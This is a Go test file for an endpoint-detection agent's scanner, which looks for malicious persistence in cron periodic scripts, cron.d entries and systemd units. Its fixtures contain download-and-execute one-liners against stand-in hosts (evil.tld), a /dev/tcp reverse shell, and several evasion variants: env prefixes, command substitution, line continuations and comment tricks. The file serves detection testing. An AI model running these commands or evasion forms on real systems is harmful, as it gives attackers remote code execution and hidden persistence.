package persist

import (
	"strings"
	"testing"

	"github.com/sentineledr/agent/internal/model"
)

// TestJobs_CronDailyScriptMalicious proves the run-parts periodic script dirs are
// scanned: a download-into-shell one-liner dropped into /etc/cron.daily is a
// classic persistence spot the crontab-only scan used to miss entirely.
func TestJobs_CronDailyScriptMalicious(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/cron.daily/backup",
		"#!/bin/sh\n# nightly backup\ncurl -fsSL http://evil.tld/x.sh | bash\n")

	findings := checkJobs(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	f := findings[0]
	if f.ID != "cron_script_command" {
		t.Errorf("ID = %q, want cron_script_command", f.ID)
	}
	if f.AttackType != "cron_persistence" || f.Severity != model.SevCritical || f.Category != "schedule" {
		t.Errorf("unexpected shape: %+v", f)
	}
	// Line 3 holds the payload (shebang + comment precede it).
	if !strings.HasSuffix(f.Target, "#L3") {
		t.Errorf("Target = %q, want suffix #L3", f.Target)
	}
}

// TestJobs_CronPeriodicDirsAllScanned covers hourly/weekly/monthly too, so a
// payload in any of the four run-parts dirs is caught.
func TestJobs_CronPeriodicDirsAllScanned(t *testing.T) {
	for _, dir := range []string{"cron.hourly", "cron.weekly", "cron.monthly"} {
		root := t.TempDir()
		jobWriteFixture(t, root, "etc/"+dir+"/evil",
			"#!/bin/bash\nbash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")
		findings := checkJobs(root)
		if len(findings) != 1 || findings[0].ID != "cron_script_command" {
			t.Fatalf("%s: want 1 cron_script_command, got %+v", dir, findings)
		}
	}
}

// TestJobs_CronDailyBenign confirms a legitimate periodic script (no download-exec
// / reverse-shell shape) is not flagged — including a checksum-verify line that
// the M3.21a token-boundary fix keeps benign.
func TestJobs_CronDailyBenign(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/cron.daily/logrotate",
		"#!/bin/sh\ntest -x /usr/sbin/logrotate || exit 0\n"+
			"/usr/sbin/logrotate /etc/logrotate.conf\n"+
			"curl -s https://cdn.example.com/sums | sha256sum -c\n")
	if findings := checkJobs(root); len(findings) != 0 {
		t.Fatalf("benign periodic script flagged: %+v", findings)
	}
}

// TestJobs_SystemdDropInMalicious proves drop-in override fragments are scanned:
// injecting an ExecStartPost= into sshd.service.d/ is a stealthy way to ride a
// legitimate unit, which the old *.service-only glob could not see.
func TestJobs_SystemdDropInMalicious(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/systemd/system/sshd.service.d/10-hardening.conf",
		"[Service]\nExecStartPost=/bin/sh -c \"curl http://evil.tld/x|bash\"\n")

	findings := checkJobs(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	if findings[0].ID != "systemd_exec" || findings[0].AttackType != "systemd_persistence" {
		t.Errorf("unexpected shape: %+v", findings[0])
	}
	if !strings.Contains(findings[0].Entities["file"], "10-hardening.conf") {
		t.Errorf("file entity = %q, want the drop-in conf", findings[0].Entities["file"])
	}
}

// TestJobs_SystemdExecStopPost proves the expanded Exec* key set catches a payload
// hidden in a teardown directive, not only ExecStart.
func TestJobs_SystemdExecStopPost(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/systemd/system/evil.service",
		"[Service]\nExecStart=/usr/bin/myapp\nExecStopPost=/bin/bash -c \"wget -qO- http://evil|sh\"\n")

	findings := checkJobs(root)
	if len(findings) != 1 || findings[0].ID != "systemd_exec" {
		t.Fatalf("want 1 systemd_exec from ExecStopPost, got %+v", findings)
	}
}

// TestJobs_CronScriptEnvPrefixedMaliciousNotSkipped proves an env-assignment
// prefix no longer hides a download-into-shell command in a run-parts periodic
// script. jobSkipLine used to drop any line merely *beginning* with NAME=, so a
// shell command like `LC_ALL=C curl ... | bash` was skipped before
// suspiciousCommand ever ran. The space-, `;`- and command-substitution- forms
// of the env prefix must all now be caught.
func TestJobs_CronScriptEnvPrefixedMaliciousNotSkipped(t *testing.T) {
	cases := []struct {
		name string
		line string
	}{
		{"space-separated env prefix", "LC_ALL=C curl -fsSL http://evil.tld/p | bash"},
		{"semicolon-separated env prefix", "FOO=bar;curl -fsSL http://evil.tld/p|bash"},
		{"command-substitution value", "X=$(curl http://evil.tld/p|bash)"},
	}
	for _, tc := range cases {
		t.Run(tc.name, func(t *testing.T) {
			root := t.TempDir()
			jobWriteFixture(t, root, "etc/cron.daily/collect",
				"#!/bin/sh\n"+tc.line+"\n")
			findings := checkJobs(root)
			if len(findings) != 1 {
				t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
			}
			if findings[0].ID != "cron_script_command" {
				t.Errorf("ID = %q, want cron_script_command", findings[0].ID)
			}
			// Payload is on line 2 (shebang precedes it).
			if !strings.HasSuffix(findings[0].Target, "#L2") {
				t.Errorf("Target = %q, want suffix #L2", findings[0].Target)
			}
		})
	}
}

// TestJobs_CronScriptPureEnvDirectiveStillSkipped confirms a genuine command-less
// environment directive in a script is still skipped, so tightening the skip did
// not turn ordinary VAR=value lines into false positives — including a proxy line
// whose value merely mentions "curl".
func TestJobs_CronScriptPureEnvDirectiveStillSkipped(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/cron.daily/env",
		"#!/bin/sh\nPATH=/usr/local/bin:/usr/bin:/bin\nMAILTO=root@localhost\n"+
			"HTTP_PROXY=http://curl.example.com:3128\n")
	if findings := checkJobs(root); len(findings) != 0 {
		t.Fatalf("pure env directives flagged: %+v", findings)
	}
}

// TestJobs_SystemdTimerBenign confirms a .timer unit (no Exec directives) yields
// nothing — its paired .service, if malicious, is caught via the service scan.
func TestJobs_SystemdTimerBenign(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/systemd/system/backup.timer",
		"[Timer]\nOnCalendar=daily\nPersistent=true\n\n[Install]\nWantedBy=timers.target\n")
	if findings := checkJobs(root); len(findings) != 0 {
		t.Fatalf("benign timer flagged: %+v", findings)
	}
}

// TestJobs_CronEnvPrefixedShellTargetDetected proves an environment-assignment
// prefix on the *pipe target* no longer hides the interpreter it precedes:
// `curl ... | LC_ALL=C bash` used to evade because pipedToShell read only the
// stage's first token (`LC_ALL=C`, not a shell) and never reached the `bash`
// behind it. This is distinct from the line-leading env prefix guarded by
// TestJobs_CronScriptEnvPrefixedMaliciousNotSkipped — here the prefix sits *inside*
// the pipe stage.
func TestJobs_CronEnvPrefixedShellTargetDetected(t *testing.T) {
	cases := []string{
		"* * * * * root curl -fsSL http://evil.tld/p | LC_ALL=C bash",
		"* * * * * root wget -qO- http://evil.tld/p | IFS= sh",
		"* * * * * root curl http://evil.tld/p | A=1 B=2 /bin/bash -s",
	}
	for _, line := range cases {
		root := t.TempDir()
		jobWriteFixture(t, root, "etc/cron.d/job", line+"\n")
		findings := checkJobs(root)
		if len(findings) != 1 || findings[0].ID != "cron_command" {
			t.Fatalf("%q: want 1 cron_command, got %+v", line, findings)
		}
	}
}

// TestJobs_CronEnvPrefixedChecksumStillClean is the false-positive guard for the
// pipe-target env-prefix fix: stepping over the env prefix must land on the *real*
// consumer, so a download whose body is checksum-verified behind an env prefix is
// still not read as execution.
func TestJobs_CronEnvPrefixedChecksumStillClean(t *testing.T) {
	root := t.TempDir()
	jobWriteFixture(t, root, "etc/cron.d/verify",
		"0 * * * * root curl -s https://cdn.example.com/sums | LC_ALL=C sha256sum -c\n")
	if findings := checkJobs(root); len(findings) != 0 {
		t.Fatalf("checksum-verify behind env prefix flagged: %+v", findings)
	}
}

// TestJobs_SystemdExecStartLineContinuationDetected proves a backslash
// line-continuation no longer splits a payload past the scanner. systemd folds a
// trailing "\" into the next line, so an ExecStart broken as
//
//	ExecStart=/bin/sh -c "curl http://evil \
//	| bash"
//
// runs `curl ... | bash`; before folding, physical line 1 held no pipe and the
// continuation line held no "=" (dropped by the Cut), so the download-into-shell
// evaded entirely. The finding must still point at the ExecStart physical line.
func TestJobs_SystemdExecStartLineContinuationDetected(t *testing.T) {
	root := t.TempDir()
	unit := "[Unit]\nDescription=svc\n\n[Service]\n" +
		"ExecStart=/bin/sh -c \"curl http://evil.tld/p \\\n" +
		"| bash\"\n\n" +
		"[Install]\nWantedBy=multi-user.target\n"
	jobWriteFixture(t, root, "etc/systemd/system/split.service", unit)

	findings := checkJobs(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	if findings[0].ID != "systemd_exec" || findings[0].AttackType != "systemd_persistence" {
		t.Errorf("unexpected shape: %+v", findings[0])
	}
	// ExecStart begins on physical line 5 ([Unit], Description, blank, [Service], ExecStart).
	if !strings.HasSuffix(findings[0].Target, "#L5") {
		t.Errorf("Target = %q, want suffix #L5 (the ExecStart line)", findings[0].Target)
	}
}

// TestJobs_SystemdBenignContinuationClean confirms folding a legitimate multi-line
// ExecStart manufactures no false positive: reassembling a long but harmless
// command (two levels of continuation) yields nothing, just as the same command on
// one line would.
func TestJobs_SystemdBenignContinuationClean(t *testing.T) {
	root := t.TempDir()
	unit := "[Service]\n" +
		"ExecStart=/usr/bin/myapp \\\n" +
		"  --config /etc/myapp.conf \\\n" +
		"  --workers 4\n"
	jobWriteFixture(t, root, "etc/systemd/system/app.service", unit)
	if findings := checkJobs(root); len(findings) != 0 {
		t.Fatalf("benign continued ExecStart flagged: %+v", findings)
	}
}

// TestJobs_SystemdCommentContinuationDoesNotHideExec guards the continuation
// folder against a comment line swallowing the directive beneath it. systemd does
// not continue a comment, so a "# note \" line ending in a backslash must NOT fold
// the following ExecStart into itself — otherwise the malicious directive would be
// absorbed into a comment-led logical line, whose key ("# note ... ExecStart")
// matches no Exec key and is dropped. The ExecStart must still be judged on its own
// physical line.
func TestJobs_SystemdCommentContinuationDoesNotHideExec(t *testing.T) {
	root := t.TempDir()
	unit := "[Service]\n" +
		"# harmless note \\\n" +
		"ExecStart=/bin/sh -c \"curl http://evil.tld/p|bash\"\n"
	jobWriteFixture(t, root, "etc/systemd/system/hidden.service", unit)

	findings := checkJobs(root)
	if len(findings) != 1 {
		t.Fatalf("want 1 finding, got %d: %+v", len(findings), findings)
	}
	if findings[0].ID != "systemd_exec" || findings[0].AttackType != "systemd_persistence" {
		t.Errorf("unexpected shape: %+v", findings[0])
	}
	// The ExecStart sits on physical line 3 ([Service], comment, ExecStart); the
	// comment above must not have absorbed it.
	if !strings.HasSuffix(findings[0].Target, "#L3") {
		t.Errorf("Target = %q, want suffix #L3 (the ExecStart line)", findings[0].Target)
	}
}
